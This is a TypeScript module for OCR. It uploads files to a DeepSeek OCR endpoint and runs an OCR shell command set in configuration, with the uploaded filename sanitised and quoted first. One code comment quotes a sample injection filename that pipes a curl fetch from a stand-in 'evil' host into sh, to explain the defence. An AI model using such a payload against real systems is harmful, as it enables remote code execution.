import { spawnSync } from 'node:child_process'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'

import { toArrayBuffer } from './bytes'

export interface OcrResult {
  text: string
  engine: string
}

/** DeepSeek OCR result page. */
export interface DeepSeekOcrPage {
  index: number
  text: string
  finishReason: 'stop' | 'length'
}

export interface DeepSeekOcrResult {
  id: string
  purpose: 'text_recognition' | 'rich_layout_recognition'
  pageCount: number
  pages: DeepSeekOcrPage[]
  usage: { inputTokens: number; outputTokens: number; totalTokens: number }
}

const SUPPORTED_OCR = new Set([
  '.pdf', '.doc', '.docx', '.ppt', '.pptx', '.png', '.jpg', '.jpeg', '.webp', '.gif', '.bmp', '.tiff', '.tif',
])

/** DeepSeek OCR: POST /v1/tools/ocr, per-page text recognition. */
export async function ocrDeepSeek(
  buffer: Buffer,
  filename: string,
  opts: { apiKey: string; baseUrl?: string; purpose?: 'text_recognition' | 'rich_layout_recognition' },
): Promise<DeepSeekOcrResult> {
  if (buffer.length > 100 * 1024 * 1024) throw new Error('DeepSeek OCR 单文件上限 100 MiB')
  const ext = String(filename).toLowerCase().slice(String(filename).lastIndexOf('.'))
  if (!SUPPORTED_OCR.has(ext)) throw new Error(`DeepSeek OCR 不支持该格式：${ext || '（无扩展名）'}`)
  const form = new FormData()
  form.append('file', new Blob([toArrayBuffer(buffer)]), filename)
  form.append('purpose', opts.purpose ?? 'text_recognition')
  const base = (opts.baseUrl ?? 'https://api.deepseek.com/v1').replace(/\/$/, '')
  const res = await fetch(`${base}/tools/ocr`, {
    method: 'POST',
    headers: { authorization: `Bearer ${opts.apiKey}` },
    body: form,
    signal: AbortSignal.timeout(200_000),
  })
  const raw = await res.text()
  if (!res.ok) throw new Error(`DeepSeek OCR HTTP ${res.status}: ${raw.slice(0, 200)}`)
  let body: any
  try {
    body = JSON.parse(raw)
  } catch {
    throw new Error(`DeepSeek OCR 返回非 JSON：${raw.slice(0, 120)}`)
  }
  if (body.error) throw new Error(`DeepSeek OCR: ${body.error.message ?? 'unknown error'}`)
  const pages: DeepSeekOcrPage[] = (body.pages ?? []).map((pg: any) => ({
    index: Number(pg.index ?? 0),
    text: String(pg.text ?? ''),
    finishReason: pg.finish_reason === 'length' ? 'length' : 'stop',
  }))
  if (!pages.length) throw new Error('DeepSeek OCR 未返回页面')
  return {
    id: String(body.id ?? ''),
    purpose: body.purpose === 'rich_layout_recognition' ? 'rich_layout_recognition' : 'text_recognition',
    pageCount: Number(body.page_count ?? pages.length),
    pages,
    usage: {
      inputTokens: Number(body.usage?.input_tokens ?? 0),
      outputTokens: Number(body.usage?.output_tokens ?? 0),
      totalTokens: Number(body.usage?.total_tokens ?? 0),
    },
  }
}

/** Join OCR pages into one Markdown-ish text block. */
export function ocrPagesToText(result: DeepSeekOcrResult): string {
  return result.pages
    .map((pg, i) => (result.pageCount > 1 ? `--- 第 ${i + 1} 页 ---\n${pg.text}` : pg.text))
    .join('\n\n')
    .trim()
}

/**
 * OCR port. Requires IFG_OCR_CMD (receives the image path as {file} and
 * prints extracted text). Returns an explicit error when unconfigured so
 * callers can fall back to "unsupported format" instead of silently failing.
 */
export function ocrImage(buffer: Buffer, filename: string): OcrResult {
  const command = process.env.IFG_OCR_CMD
  if (!command) throw new Error('OCR is not configured (set IFG_OCR_CMD)')
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'ifg-ocr-'))
  // The upload's filename is attacker-controlled: keep only the basename (no `../` escapes)
  // and quote it, so a name like `x';curl evil|sh;'.png` cannot reach the shell as code.
  const safeName = path.basename(filename).replace(/[^\w.-]/g, '_').slice(-80) || 'upload'
  const file = path.join(dir, safeName)
  try {
    fs.writeFileSync(file, buffer)
    const quoted = `'${file.replace(/'/g, `'\\''`)}'`
    const out = spawnSync('/bin/sh', ['-c', command.replace(/\{file\}/g, quoted)], { timeout: 60_000, maxBuffer: 8 * 1024 * 1024 })
    if (out.status !== 0) throw new Error(`OCR command failed: ${String(out.stderr ?? '').slice(0, 200)}`)
    return { text: String(out.stdout ?? '').trim(), engine: 'command' }
  } finally {
    fs.rmSync(dir, { recursive: true, force: true })
  }
}
